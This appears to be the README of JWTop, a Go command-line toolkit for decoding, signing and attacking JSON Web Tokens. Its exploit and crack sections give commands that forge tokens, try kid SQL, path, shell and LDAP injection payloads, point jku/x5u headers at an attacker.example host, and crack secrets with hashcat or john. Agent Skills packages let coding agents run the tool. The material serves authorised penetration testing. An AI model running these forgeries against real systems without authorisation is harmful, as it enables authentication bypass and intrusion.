<div align="center">

<img src="https://www.cerberauth.com/logos/jwtop.png" height="150" alt="jwtop logo">

# JWTop

**A fast, developer-friendly JWT operations toolkit — decode, verify, create, sign, crack, and exploit JSON Web Tokens.**

[![Join Discord](https://img.shields.io/discord/1242773130137833493?label=Discord&style=for-the-badge)](https://www.cerberauth.com/community)
[![Build](https://img.shields.io/github/actions/workflow/status/cerberauth/jwtop/ci.yml?branch=main&label=build&style=for-the-badge)](https://github.com/cerberauth/jwtop/actions/workflows/ci.yml)
[![Release](https://img.shields.io/github/v/release/cerberauth/jwtop?sort=semver&style=for-the-badge)](https://github.com/cerberauth/jwtop/releases)
[![Coverage](https://img.shields.io/codecov/c/gh/cerberauth/jwtop?token=BD1WPXJDAW&style=for-the-badge)](https://codecov.io/gh/cerberauth/jwtop)
[![GoDoc](https://img.shields.io/badge/godoc-reference-5272B4.svg?style=for-the-badge)](https://godoc.org/github.com/cerberauth/jwtop)
[![Stars](https://img.shields.io/github/stars/cerberauth/jwtop?style=for-the-badge)](https://github.com/cerberauth/jwtop)
[![License](https://img.shields.io/github/license/cerberauth/jwtop?style=for-the-badge)](https://github.com/cerberauth/jwtop/blob/main/LICENSE)

</div>

---

JWTop is a CLI for working with JSON Web Tokens. It covers the full JWT lifecycle — decoding, verifying, creating, and signing tokens — plus a security-testing layer for probing and exploiting common JWT vulnerabilities. (It's also available as a Go library — see [Library Usage](#library-usage) at the end of this README.)

- **Inspect** — decode, diff, and verify tokens from the terminal, with human-readable claim descriptions and expiry status
- **Mint** — create, sign, and re-sign tokens, and generate signing keys/secrets for any supported algorithm
- **Attack** — built-in exploit primitives (alg=none, HMAC confusion, kid injection, JWK header injection, blank secret, null signature, psychic signature) and a server vulnerability scanner

> **Disclaimer:** The `exploit` and `crack` functionality is intended for authorised security testing, penetration testing, CTF competitions, and educational purposes only. Never test systems you do not own or have explicit written permission to test.

---

## Features

| Feature |
|---------|
| Decode JWT (no verification), with claim descriptions and expiry status |
| Verify signature (HMAC, RSA, ECDSA, JWKS) |
| Diff two or more tokens (header/claims/signature) |
| Create and sign new tokens |
| Generate signing keys / secrets (RSA, EC, EdDSA, HMAC) |
| Re-sign existing tokens |
| Crack HMAC secret (dictionary attack, optional john/hashcat fallback) |
| Probe server for JWT vulnerabilities |
| alg=none bypass |
| Blank secret |
| Null signature |
| HMAC confusion (RSA/EC → HMAC) |
| Psychic signature (ECDSA r=0, s=0) |
| kid injection (SQL, path traversal, command, LDAP, raw) |
| JWK header injection (CVE-2018-0114) |

---

## Installation

**Using `go install`:**

```sh
go install github.com/cerberauth/jwtop@latest
```

**Using Docker:**

```sh
docker run --rm ghcr.io/cerberauth/jwtop decode $TOKEN
```

See [Docker](#docker) below for volume mounts, Compose, and CI usage.

**From source:**

```sh
git clone https://github.com/cerberauth/jwtop.git
cd jwtop
go build -o jwtop .
```

---

## Docker

Images are published on every release. The entrypoint is the `jwtop` binary, so any CLI command works after the image name:

```sh
docker run --rm ghcr.io/cerberauth/jwtop decode $TOKEN
```

Also available at `cerberauth/jwtop` on Docker Hub.

Commands that need a file on disk (`verify --key`, `crack --wordlist`, ...) require a volume mount:

```sh
docker run --rm -v "$(pwd)":/data ghcr.io/cerberauth/jwtop \
  crack $TOKEN --url https://api.example.com/protected --wordlist /data/secrets.txt
```

See the [Docker guide](https://www.cerberauth.com/docs/jwtop/docker/) for Compose usage, network joining to probe a co-located server, and building the dev image from source.

### `:hashcat` / `:john` image tags

The default image is `distroless` — no shell, no package manager — so `--john`/`--hashcat` (see [External cracking tools](#external-cracking-tools-john--hashcat)) can't run inside it. Two extra tags carry each tool preinstalled instead:

```sh
# hashcat + a CPU OpenCL runtime, on PATH
docker run --rm -v "$(pwd)":/data ghcr.io/cerberauth/jwtop:hashcat \
  crack $TOKEN --wordlist /data/secrets.txt --hashcat

# john-the-ripper (the "jumbo" build, with the HMAC-SHA* formats), on PATH
docker run --rm -v "$(pwd)":/data ghcr.io/cerberauth/jwtop:john \
  crack $TOKEN --wordlist /data/secrets.txt --john
```

Published for both `cerberauth/jwtop` and `ghcr.io/cerberauth/jwtop`, for `linux/amd64`, `linux/arm64`, and `linux/arm/v7`, alongside version-pinned equivalents (`vX.Y.Z-hashcat`, `vX-hashcat`, and the `-john` equivalents).

> `--john`/`--hashcat` (see [External cracking tools](#external-cracking-tools-john--hashcat)) need the respective binaries, which the default distroless image doesn't have — use the `:hashcat` or `:john` image tags instead, or run jwtop outside Docker.

---

## CLI Usage

```
jwtop [command] [flags]

Commands:
  find      Extract JWT tokens from text, a file, or stdin
  decode    Decode and pretty-print a JWT
  diff      Compare two or more JWTs and show header/claims/signature differences
  verify    Verify a JWT signature
  create    Create and sign a new JWT
  sign      Re-sign an existing JWT
  crack     Probe a server for JWT vulnerabilities
  exploit   Apply a known exploit to a JWT
  catalog   Browse the checks and findings offline
  version   Print version information
```

Every command that accepts a `<token>` argument also reads it from stdin when the argument is omitted, so `find` composes directly into a pipeline: `jwtop find --file page.html | jwtop decode`.

### find

Extract JWT tokens hidden anywhere in text — a URL, a JSON payload, an HTML page, an `Authorization` header, a log file — and print each one found, one per line.

```sh
jwtop find [text]
jwtop find --file <path>
echo <text> | jwtop find
```

```sh
# Extract every JWT from a captured HTTP response
curl -s https://api.example.com/profile | jwtop find

# Decode the first JWT found in a file
jwtop find --file response.html | head -1 | jwtop decode

# Verify every JWT in a log file
jwtop find --file app.log | while read tok; do
  jwtop verify "$tok" --secret mysecret && echo "OK: $tok"
done
```

---

### decode

Decode and pretty-print a JWT without verifying the signature. By default, recognized header/claim fields get a short description appended right next to the value as an inline `// comment`, `exp`/`nbf`/`iat` also show a human-readable date, and a one-line expiry status is printed after the signature. Pass `--raw` for plain, valid JSON with none of that — e.g. for piping into `jq`.

```sh
jwtop decode <token>
echo <token> | jwtop decode
jwtop decode --raw <token>
```

```sh
jwtop decode eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJleHAiOjE3MzU2ODk2MDAsInN1YiI6MTIzNDU2Nzg5MH0.jMhZZlt521nYVwt2toBcu_JmifJj9cqDFHftZvZhWOs
```

Output:

```
Header:
{
  "alg": "HS256",  // Algorithm — how the token is signed (or "none")
  "typ": "JWT"  // Type — media type of the token, typically "JWT"
}

Claims:
{
  "exp": 1735689600,  // Expiration Time — token must be rejected after this time — 2025-01-01T00:00:00Z (616 days ago)
  "sub": 1234567890  // Subject — the principal the token is about
}

Signature:
jMhZZlt521nYVwt2toBcu_JmifJj9cqDFHftZvZhWOs

⚠ Token is EXPIRED (expired 616 days ago)
```

---

### diff

Compare a base JWT against one or more other JWTs and report which header fields, claims, and the signature differ. Exits `1` if any differences are found — useful as a CI gate to catch unexpected token drift.

```sh
jwtop diff <base-token> <other-token> [<other-token>...]
jwtop find --file page.html | jwtop diff
```

`--format text` (default) prints a human-readable summary; `--format json` prints a machine-readable report for scripts and automation.

```sh
jwtop diff $OLD_TOKEN $NEW_TOKEN
```

Output:

```
Base: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...

--- Token 1: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
  Claims:
    - iat: 1516239022
    - name: "John Doe"
    + role: "admin"
  Signature: changed
```

```sh
jwtop diff $OLD_TOKEN $NEW_TOKEN --format json | jq '.diffs[0].claims'
```

---

### verify

Verify a JWT signature and print its claims. Exits `1` if the token is invalid.

```sh
jwtop verify <token> [--secret <secret>] [--key <pem-file>] [--jwks <uri>]
```

| Flag | Description |
|------|-------------|
| `--secret` | HMAC secret string |
| `--key` | Path or URL to PEM public (or private) key file |
| `--jwks` | JWKS endpoint URI |

```sh
# HMAC
jwtop verify $TOKEN --secret mysecret

# RSA/ECDSA public key (file or URL)
jwtop verify $TOKEN --key /path/to/public.pem
jwtop verify $TOKEN --key https://example.com/public.pem

# JWKS endpoint
jwtop verify $TOKEN --jwks https://example.com/.well-known/jwks.json
```

---

### create

Create and sign a new JWT.

```sh
jwtop create --alg <alg> (--secret <secret> | --key <pem-file>) [options]
```

| Flag | Description |
|------|-------------|
| `--alg` | Signing algorithm, e.g. `HS256`, `RS256`, `ES256` **(required)** |
| `--secret` | HMAC secret string |
| `--key` | Path or URL to PEM private key file |
| `--claim key=value` | Custom claim (repeatable) |
| `--sub` | Subject claim |
| `--iss` | Issuer claim |
| `--aud` | Audience claim |
| `--exp` | Expiration duration, e.g. `1h`, `30m` |
| `--iat` | Include issued-at claim |

Claim values are auto-parsed: integers and booleans are stored as their native types; everything else as a string.

```sh
# HS256 with claims
jwtop create --alg HS256 --secret mysecret \
  --sub user123 --iss myapp --exp 1h --iat \
  --claim role=admin --claim plan=pro

# RS256 with a private key
jwtop create --alg RS256 --key /path/to/private.pem --sub user123 --exp 24h
```

---

### genkey

Generate signing key material for an algorithm, with the parameters under your
control but weak choices refused: RSA keys are at least 2048 bits, HMAC secrets
at least the MAC output size, and every byte comes from the `crypto/rand`
CSPRNG. Private keys and secrets are PKCS#8 / PKIX PEM or an encoding you pick.

```sh
jwtop genkey --alg <alg> [options]
```

| Flag | Description |
|------|-------------|
| `--alg` | Target algorithm: `HS256`/`384`/`512`, `RS*`, `PS*`, `ES256`/`384`/`512`, `EdDSA` **(required)** |
| `--rsa-bits` | RSA modulus size (RSA only; default `2048`, minimum `2048`) |
| `--secret-bytes` | HMAC secret length in bytes (HMAC only; default matches the MAC output size) |
| `--secret-format` | HMAC secret encoding: `base64url` (default), `base64`, `hex`, `raw` |
| `--out` | Write to this path instead of stdout; the public key goes to `<out>.pub` |
| `--force` | Overwrite existing files at `--out` |
| `--public-only` | Emit only the public key (asymmetric algorithms only) |

```sh
# HS256 secret to stdout (base64url)
jwtop genkey --alg HS256

# 64-byte HS512 secret as hex
jwtop genkey --alg HS512 --secret-bytes 64 --secret-format hex

# RSA 3072-bit key pair to files: private.pem (0600) + private.pem.pub (0644)
jwtop genkey --alg RS256 --rsa-bits 3072 --out private.pem

# ECDSA P-256 key pair, then mint a token with it
jwtop genkey --alg ES256 --out es256
jwtop create --alg ES256 --key es256 --sub user123
```

> Treat the printed private key or secret as a credential: store it in a secret
> manager, never commit it, and rotate it on a schedule.

---

### sign

Re-sign an existing JWT with a new algorithm or key. Original claims are preserved.

```sh
jwtop sign <token> --alg <alg> (--secret <secret> | --key <pem-file>)
```

| Flag | Description |
|------|-------------|
| `--alg` | Target signing algorithm, or `none` **(required)** |
| `--secret` | HMAC secret string |
| `--key` | Path or URL to PEM private key file |

```sh
# Change algorithm and key
jwtop sign $TOKEN --alg RS256 --key /path/to/private.pem

# Strip signature (alg=none)
jwtop sign $TOKEN --alg none
```

---

### crack

Analyse a JWT for vulnerabilities. Without `--url` the analysis is **offline** (pure cryptographic checks, no network). With `--url` each exploit technique probes a live server.

```sh
# Offline — no URL required
jwtop crack <token> [--wordlist <file>] [--secret <s>...] [--workers <n>]

# Online — probe a live server
jwtop crack <token> --url <url> [--expected-status <n>] [--key <pem-file>] [--wordlist <file>] [--secret <s>...] [--workers <n>] [--delay <duration>]

# Online — add claim-mutation fuzzing
jwtop crack <token> --url <url> --fuzz [--fuzz-max-string-len <n>]
```

| Flag | Description |
|------|-------------|
| `--url` | Target URL to probe (omit for offline analysis) |
| `--expected-status` | HTTP status that signals a successful exploit (default `200`) |
| `--key` | Path or URL to PEM public key for the `hmacconfusion` probe |
| `--wordlist` | Path to a newline-delimited file of candidate secrets |
| `--secret` | Explicit candidate secret (repeatable) |
| `--workers` | Concurrent workers for secret brute-force (default `8`) |
| `--delay` | Delay between probe requests to the target URL, e.g. `200ms` (default: no delay) |
| `--kid-sql-table` | Table name for the kid SQL injection payload (default `tokens`) |
| `--kid-path` | File path for the kid path traversal payload (default: try several common scenarios — `/dev/null` and a range of `../` depths, a filter-bypass variant, and the Windows `NUL` device) |
| `--jku-server-addr` | Bind address for a local JWKS server used by the `jkuinjection` check, e.g. `0.0.0.0:8089` — must be an address the *target* can reach, not just jwtop (`127.0.0.1`/`localhost` only work when the target runs on the same host as jwtop); check is skipped if unset. See [callback requirements](#callback-requirements-jkuinjection--x5uinjection) below |
| `--x5u-server-addr` | Bind address for a local certificate server used by the `x5uinjection` check, e.g. `0.0.0.0:8090` — same reachability requirement as `--jku-server-addr`; check is skipped if unset |
| `--token-in` | Where to place the exploited JWT: `header`, `cookie`, `query`, or `body` (default `header`) |
| `--token-name` | Header/cookie/query/form-field name for the JWT (default `Authorization` for header, `token` otherwise) |
| `--token-prefix` | Value prefix before the token, e.g. `Bearer ` (default `Bearer ` only for the default Authorization header) |
| `--john` | Fall back to the external `john` (john-the-ripper) tool for HMAC secret cracking if the built-in dictionary attack doesn't find it |
| `--john-path` | Path to the `john` binary — passing this implies `--john`, so PATH resolution is only needed when this is omitted |
| `--hashcat` | Fall back to the external `hashcat` tool for HMAC secret cracking if the built-in dictionary attack doesn't find it |
| `--hashcat-path` | Path to the `hashcat` binary — passing this implies `--hashcat`, so PATH resolution is only needed when this is omitted |
| `--crack-timeout` | Max time to let `john`/`hashcat` run before stopping them (default `5m`) |
| `--fuzz` | Enable claim-mutation fuzzing (type confusion, oversized strings, special characters, null) and flag responses that diverge from the baseline — requires `--url` |
| `--fuzz-max-string-len` | Length of the oversized-string payload used by `--fuzz` (default `10000`) |
| `--other-audience-token` | Validly signed token issued for another audience, sent by `jwt.audience_not_validated` |
| `--other-issuer-token` | Validly signed token issued by another issuer of the same identity provider, sent by `jwt.issuer_not_validated` |
| `--signing-key` | Path or URL to the PEM private key matching the token, used to re-sign tokens with modified claims (HMAC tokens use the cracked secret) |
| `--max-token-lifetime` | Token lifetime above which `jwt.long_lifetime` reports the token (default `24h`) |

`--john`/`--hashcat` are entirely optional and off by default; when either tool is detected on `PATH` but not enabled, jwtop prints a one-line suggestion to stderr. See [External cracking tools](#external-cracking-tools-john--hashcat) below.

**Offline checks** (cryptographic proof, no server needed):

| Check | What it detects |
|-------|----------------|
| `algnone` | Token already uses `alg=none` |
| `blanksecret` | Token is signed with an empty HMAC secret |
| `nullsig` | Token has an empty signature segment |
| `weaksecret` | Cracks the HMAC signing secret via dictionary attack |

**Online-only checks** (require `--url`): `algnone` (×4 casing variants), `hmacconfusion` (requires `--key`), `psychicsig` (ECDSA-only), `kidinjection` (SQL injection via `--kid-sql-table`, path traversal ×9 path variants — narrow to one with `--kid-path`), `jwkinjection` (RSA/ECDSA-only, CVE-2018-0114), `jkuinjection` (RSA/ECDSA-only, requires `--jku-server-addr`), `x5cinjection` (RSA/ECDSA-only), `x5uinjection` (RSA/ECDSA-only, requires `--x5u-server-addr`), `fuzz` (claim-mutation fuzzing, opt-in via `--fuzz`).

**Claim validation checks**: `jwt.missing_expiry` and `jwt.long_lifetime` (offline, threshold `--max-token-lifetime`), `jwt.expired_accepted` (online, the given token is expired), `jwt.audience_not_validated` and `jwt.issuer_not_validated` (online, token from `--other-audience-token` / `--other-issuer-token`, or the token re-signed with another `aud` / `iss`), `jwt.claim_removal` (online, `iss`, `aud`, `sub`, `exp`, `nbf`, `iat` removed one at a time and together) and `jwt.scope_not_validated` (online, scope and role claims removed). Checks that re-sign need the cracked HMAC secret or `--signing-key`, and are skipped otherwise.

**`fuzz`** — off by default, enabled with `--fuzz`. Complements the fixed checks above by mutating every claim value (type confusion, an oversized string, special characters, an explicit null) and comparing each mutated response against a reference response captured from the original token. It flags a mutation when the response diverges: a `5xx` status, a leaked stack trace/exception, or a body length far from the reference's — signs of a parsing bug the fixed checks don't target. `--fuzz-max-string-len` controls the oversized-string payload length.

> Command and LDAP kid injection (`jwtop exploit kidinjection --mode command|ldap`) are exploit-only for now — the `crack` server probe does not yet include these two techniques.

#### Callback requirements (`jkuinjection` / `x5uinjection`)

Both checks work by standing up a local server (a JWKS endpoint for `jkuinjection`, a certificate endpoint for `x5uinjection`) and pointing the forged token's `jku`/`x5u` header at it, so the target fetches attacker-controlled key material when it validates the token. For that to happen, `--jku-server-addr`/`--x5u-server-addr` must be a bind address the *target server* can actually reach over the network — not merely an address jwtop itself can bind to.

- `127.0.0.1:0` / `localhost:0` only work when the target runs on the same host as jwtop (e.g. testing a local dev server). Against a remote target, bind to a publicly reachable interface and port instead — `0.0.0.0:8089` behind a port you've opened on your host/firewall, or the local endpoint of a reverse tunnel (ngrok, a VPS with a forwarded port, etc.) that the target can resolve and connect to.
- Leave the flag unset and the check is skipped outright — jwtop has no way to guess an address the target can reach, so it doesn't try.
- Internally, each check calls `exploit.JKUInjectionWithLocalServer`/`exploit.X5UInjectionWithLocalServer`, which starts the server on the given address via `exploit.NewJWKSServer`/`exploit.NewCertServer` and reads the URL to inject from the returned server's `URL()` method — so whatever address you pass is exactly what ends up in the forged token's header, with no extra translation.

```sh
# Offline — detect cryptographic weaknesses
jwtop crack $TOKEN

# Offline — crack the signing secret with a wordlist
jwtop crack $TOKEN --wordlist /path/to/secrets.txt --secret mysecret

# Online — probe a server with all techniques
jwtop crack $TOKEN --url https://api.example.com/protected

# Online — include hmacconfusion probe
jwtop crack $TOKEN --url https://api.example.com/protected --key public.pem

# Online — JWT expected in a cookie instead of Authorization header
jwtop crack $TOKEN --url https://api.example.com/protected --token-in cookie --token-name session

# Online — JWT expected as a query parameter
jwtop crack $TOKEN --url https://api.example.com/protected --token-in query --token-name access_token

# Online — JWT expected in a form-encoded POST body
jwtop crack $TOKEN --url https://api.example.com/protected --token-in body --token-name jwt

# Online — JWT expected in a custom header
jwtop crack $TOKEN --url https://api.example.com/protected --token-in header --token-name X-Auth-Token --token-prefix "Token "

# Online — add claim-mutation fuzzing to the fixed check set
jwtop crack $TOKEN --url https://api.example.com/protected --fuzz
```

Exits `0` when at least one vulnerability was found, `1` when none were. Only findings with at least the `--min-confidence` level count.

Each finding carries a `confidence`: `confirmed` (verified, such as a cracked secret or a forged token accepted where an invalid one is rejected, or a plain fact of the token), `firm` (strong signal, not verified) or `tentative` (heuristic, or a legitimate API could answer the same, such as a claim-fuzzing divergence). `--min-confidence` is `firm` by default: `tentative` findings are left out of the terminal view, which says how many. `--output` and `--report-url` always get every finding.

A probe whose response differs from the invalid token's is sent a second time, so a transient response is not reported; when it cannot be repeated, the finding is at most `firm`. Reports carry both exchanges as evidence, the probe's and the invalid token's, with tokens and credential headers masked.

#### External cracking tools (john / hashcat)

The built-in dictionary attack is a pure-Go, in-process brute force — fine for the embedded wordlist, but no match for `john`/`hashcat` on large wordlists. Both are optional and off by default:

```sh
# Fall back to john if the built-in attack misses
jwtop crack $TOKEN --wordlist /path/to/rockyou.txt --john

# Fall back to hashcat, with a custom binary path and a longer timeout
jwtop crack $TOKEN --wordlist /path/to/rockyou.txt --hashcat-path /opt/hashcat/hashcat.bin --crack-timeout 30m
```

- jwtop auto-detects whether `john`/`hashcat` are installed on `PATH` and, if a tool is available but neither its bool flag nor its `-path` flag was passed, prints `[i] john detected on PATH — pass --john (or --john-path) ...` (or the hashcat equivalent) to stderr.
- If a tool is enabled but doesn't finish before `--crack-timeout`, it's stopped and jwtop prints `[!] <tool> timed out after <duration> without finding the secret — try a larger --crack-timeout or a smaller wordlist` rather than silently reporting "not found".
- **Docker**: the default published image is `distroless` (no shell, no package manager), so `--john`/`--hashcat` cannot work inside it. Use the `:hashcat` or `:john` image tags instead (see [`:hashcat` / `:john` image tags](#hashcat--john-image-tags) above), or run jwtop on the host.
- **Installing the tools** (Debian/Ubuntu):
  ```sh
  # hashcat + a CPU OpenCL runtime (hashcat errors "No devices found" without
  # one on machines with no GPU/vendor OpenCL driver)
  sudo apt update
  sudo apt install hashcat pocl-opencl-icd
  hashcat -I   # confirm a usable device is listed

  # john the ripper: `apt install john` alone is NOT enough — that's John
  # "core" 1.8.0, which lacks the HMAC-SHA256/384/512 formats this feature
  # needs. Install the community "jumbo" build via snap instead:
  sudo snap install john-the-ripper
  john --list=formats | grep -i hmac   # confirm HMAC formats are present
  ```
  The snap package installs under strict confinement (only `home` and `removable-media` are granted — no `/tmp` access), so jwtop keeps john's working files under `$HOME` rather than the system temp directory to remain compatible with it.

---

### exploit

Apply a known security exploit to an existing JWT and print the modified token. Each subcommand is a standalone technique.

```sh
jwtop exploit <subcommand> <token> [flags]
```

| Subcommand | Description |
|------------|-------------|
| `algnone` | Set `alg=none` and strip the signature |
| `blanksecret` | Re-sign with an empty HMAC secret |
| `nullsig` | Strip the signature, keep the original `alg` header |
| `hmacconfusion` | Re-sign an RSA/ECDSA token as HMAC using the public key PEM |
| `psychicsig` | Re-sign an ECDSA token with an all-zero (r=0, s=0) signature |
| `weaksecret` | Dictionary-attack the HMAC signing secret |
| `kidinjection` | Manipulate the `kid` header field and re-sign |
| `jwkinjection` | Embed a self-signed JWK in the header and re-sign (CVE-2018-0114) |
| `jkuinjection` | Point `jku` at an attacker-controlled JWKS URL and re-sign |
| `x5cinjection` | Embed a self-signed certificate in the `x5c` header and re-sign |
| `x5uinjection` | Point `x5u` at an attacker-controlled certificate URL and re-sign |

**algnone**

```sh
jwtop exploit algnone $TOKEN
jwtop exploit algnone --all $TOKEN   # emit all capitalisation variants
```

**blanksecret**

```sh
jwtop exploit blanksecret $TOKEN
```

**nullsig**

```sh
jwtop exploit nullsig $TOKEN
```

**hmacconfusion** — re-signs `RS*/ES*/PS*` tokens as their HMAC equivalent using the server's public key PEM as the secret.

```sh
jwtop exploit hmacconfusion $TOKEN --key /path/to/public.pem
jwtop exploit hmacconfusion $TOKEN --key https://example.com/public.pem
```

**psychicsig** — re-signs `ES256`/`ES384`/`ES512` tokens with an all-zero `r=0, s=0` signature (CVE-2022-21449, "psychic signatures in Java").

```sh
jwtop exploit psychicsig $TOKEN
```

**weaksecret** — dictionary-attack the HMAC signing secret.

```sh
jwtop exploit weaksecret $TOKEN                                   # built-in wordlist
jwtop exploit weaksecret $TOKEN --secret mysecret --secret s3cr3t # explicit guesses
jwtop exploit weaksecret $TOKEN --wordlist /path/to/secrets.txt   # custom wordlist
jwtop exploit weaksecret $TOKEN --wordlist /path/to/rockyou.txt --hashcat  # fall back to hashcat if the built-in attack misses
```

| Flag | Description |
|------|-------------|
| `--wordlist` | Newline-delimited file of candidate secrets |
| `--secret` | Explicit candidate secret (repeatable) |
| `--workers` | Concurrent workers (default `8`) |
| `--john` | Fall back to the external `john` tool if the built-in attack doesn't find the secret |
| `--john-path` | Path to the `john` binary — passing this implies `--john` |
| `--hashcat` | Fall back to the external `hashcat` tool if the built-in attack doesn't find the secret |
| `--hashcat-path` | Path to the `hashcat` binary — passing this implies `--hashcat` |
| `--crack-timeout` | Max time to let `john`/`hashcat` run before stopping them (default `5m`) |

Prints the recovered secret on success (exit `0`), exits `1` when not found. `--john`/`--hashcat` behave exactly as in [`crack`](#external-cracking-tools-john--hashcat): optional, off by default, auto-detected with a stderr advisory when available but unused, and installable per the instructions there.

**kidinjection** — manipulate the `kid` header and re-sign.

```sh
jwtop exploit kidinjection --mode sql $TOKEN                              # SQL injection (table: tokens)
jwtop exploit kidinjection --mode sql --sql-table keys $TOKEN             # SQL injection (custom table)
jwtop exploit kidinjection --mode sql --all $TOKEN                        # one token per candidate table name
jwtop exploit kidinjection --mode path $TOKEN                             # path traversal to /dev/null
jwtop exploit kidinjection --mode path --path /proc/sys/kernel/ns_last_pid $TOKEN  # custom path
jwtop exploit kidinjection --mode path --all $TOKEN                       # one token per path traversal variant
jwtop exploit kidinjection --mode command $TOKEN                         # shell metacharacter payload ("; id")
jwtop exploit kidinjection --mode command --all $TOKEN                   # one token per shell payload variant
jwtop exploit kidinjection --mode ldap $TOKEN                            # LDAP filter injection payload
jwtop exploit kidinjection --mode ldap --all $TOKEN                      # one token per LDAP payload variant
jwtop exploit kidinjection --mode raw --kid "../../etc/passwd" --secret "" $TOKEN
```

`command` mode targets servers that shell out using the `kid` value to locate a key file (e.g. `openssl ... -in keys/$kid.pem`). `ldap` mode targets servers that interpolate the `kid` value into an LDAP search filter to resolve a signing key (e.g. `(&(objectClass=key)(kid=$kid))`).

| Flag | Description |
|------|-------------|
| `--mode` | `sql`, `path`, `command`, `ldap`, or `raw` (default `sql`) |
| `--kid` | Override the kid value |
| `--secret` | HMAC secret to sign with (overrides mode default) |
| `--sql-table` | Table name for `sql` mode payload (default `tokens`) |
| `--path` | File path for `path` mode payload (default `/dev/null`) |
| `--all` | Print one token per known payload variant for the selected mode (not valid with `raw`) |

**jwkinjection** — generates a self-signed RSA/ECDSA key pair, embeds the public key directly in the token's `jwk` header field, and re-signs with the matching private key (CVE-2018-0114). Servers that trust an embedded `jwk` instead of validating against a known keyset accept the forged token.

```sh
jwtop exploit jwkinjection $TOKEN                            # generates an RS256 key pair
jwtop exploit jwkinjection $TOKEN --alg ES256                 # generates an ES256 key pair
jwtop exploit jwkinjection $TOKEN --key /path/to/private.pem  # re-sign with an existing key instead
```

| Flag | Description |
|------|-------------|
| `--alg` | Signing algorithm for the generated key pair (default `RS256`) |
| `--key` | Path or URL to PEM private key file (overrides generating a new key pair) |

**jkuinjection** — generates a self-signed RSA/ECDSA key pair, points the token's `jku` header at `--url`, and re-signs with the matching private key. `--url` must serve a JWKS document containing the matching public key — this command only sets the header and signs; it does not host the JWKS itself. Servers that fetch `jku` and trust its contents without validating the URL against an allowlist accept the forged token. To have jwtop also host the JWKS during a live probe, use `jwtop crack --jku-server-addr` instead.

```sh
jwtop exploit jkuinjection $TOKEN --url https://attacker.example/.well-known/jwks.json                            # generates an RS256 key pair
jwtop exploit jkuinjection $TOKEN --alg ES256 --url https://attacker.example/.well-known/jwks.json                # generates an ES256 key pair
jwtop exploit jkuinjection $TOKEN --key /path/to/private.pem --url https://attacker.example/.well-known/jwks.json # re-sign with an existing key instead
```

| Flag | Description |
|------|-------------|
| `--alg` | Signing algorithm for the generated key pair (default `RS256`) |
| `--key` | Path or URL to PEM private key file (overrides generating a new key pair) |
| `--url` | Attacker-controlled URL serving a JWKS with the matching public key (required) |

**x5cinjection** — generates a self-signed RSA/ECDSA key pair and a throwaway X.509 certificate, embeds the certificate's DER bytes directly in the token's `x5c` header field, and re-signs with the matching private key. Servers that trust a certificate embedded in `x5c` instead of validating it against a pinned CA or certificate store accept the forged token.

```sh
jwtop exploit x5cinjection $TOKEN                            # generates an RS256 key pair
jwtop exploit x5cinjection $TOKEN --alg ES256                 # generates an ES256 key pair
jwtop exploit x5cinjection $TOKEN --key /path/to/private.pem  # re-sign with an existing key instead
```

| Flag | Description |
|------|-------------|
| `--alg` | Signing algorithm for the generated key pair (default `RS256`) |
| `--key` | Path or URL to PEM private key file (overrides generating a new key pair) |

**x5uinjection** — generates a self-signed RSA/ECDSA key pair and a throwaway X.509 certificate, points the token's `x5u` header at `--url`, and re-signs with the matching private key. `--url` must serve the certificate as a PEM document — this command only sets the header and signs; it does not host the certificate itself. Servers that fetch `x5u` and trust its contents without validating the URL against an allowlist or pinned CA accept the forged token. To have jwtop also host the certificate during a live probe, use `jwtop crack --x5u-server-addr` instead.

```sh
jwtop exploit x5uinjection $TOKEN --url https://attacker.example/cert.pem                            # generates an RS256 key pair
jwtop exploit x5uinjection $TOKEN --alg ES256 --url https://attacker.example/cert.pem                # generates an ES256 key pair
jwtop exploit x5uinjection $TOKEN --key /path/to/private.pem --url https://attacker.example/cert.pem # re-sign with an existing key instead
```

| Flag | Description |
|------|-------------|
| `--alg` | Signing algorithm for the generated key pair (default `RS256`) |
| `--key` | Path or URL to PEM private key file (overrides generating a new key pair) |
| `--url` | Attacker-controlled URL serving a PEM certificate with the matching public key (required) |

---

### catalog

Browse the checks `crack` runs and the findings they report (severity, CVSS 4.0 vector, CWE, CAPEC, OWASP, implications, dependencies) without network access. On a terminal it opens an interactive browser (`tab` switches tabs, `/` filters, `1`-`9` follow links, `b` goes back).

```bash
jwtop catalog
jwtop catalog findings --min-cvss 9
jwtop catalog checks --cwe CWE-345 --json
jwtop catalog show jwt-kid-injection
```

---

## Agent Skills

This repo ships four Agent Skills under [`skills/`](./skills) — portable `SKILL.md` packages that teach a coding agent how to drive `jwtop` for decoding, auditing, and forging JWTs from plain-language requests instead of typed commands. The format is open and not tied to any one tool — Claude Code, Cursor, OpenCode, Codex, and other agents that support `SKILL.md` packages can all use them.

| Skill | Triggers on |
|---|---|
| [`jwtop`](./skills/jwtop) | General driver for the full CLI — decode, verify, create, sign, crack, exploit |
| [`jwt-decode-explain`](./skills/jwt-decode-explain) | "What's in this token" — plain-language decode + risk explanation, read-only |
| [`jwt-security-audit`](./skills/jwt-security-audit) | "Is this token/API secure" — runs `crack`, translates findings into a verdict + remediation |
| [`jwt-token-forge`](./skills/jwt-token-forge) | "Generate a test JWT with claims X" — mints signed fixture tokens, generates keys as needed |

### Install

The easiest way, for any agent, is `npx skills` — it detects which agent you're using and installs into the right directory automatically:

```sh
npx skills add cerberauth/jwtop --skill jwtop
npx skills add cerberauth/jwtop --skill jwt-decode-explain
npx skills add cerberauth/jwtop --skill jwt-security-audit
npx skills add cerberauth/jwtop --skill jwt-token-forge
```

**Manual install, Claude Code:** auto-discovers skills from `.claude/skills/` (project) or `~/.claude/skills/` (personal) — a plain top-level `skills/` directory isn't picked up on its own.

Inside a `jwtop` checkout:

```sh
ln -s ../skills .claude/skills
```

In any other project, to use these skills everywhere:

```sh
cp -r skills/jwtop skills/jwt-decode-explain skills/jwt-security-audit skills/jwt-token-forge ~/.claude/skills/
```

**Manual install, other agents** — consult your tool's docs for where it looks for `SKILL.md` packages; the files here follow the same open format, no jwtop-specific conventions.

Then ask your agent things like "what's in this JWT", "audit this token for vulnerabilities", or "give me an RS256 test token with sub=user123" — the matching skill triggers automatically.

---

## Supported Algorithms

| Family | Algorithms |
|--------|-----------|
| HMAC | HS256, HS384, HS512 |
| RSA | RS256, RS384, RS512 |
| RSA-PSS | PS256, PS384, PS512 |
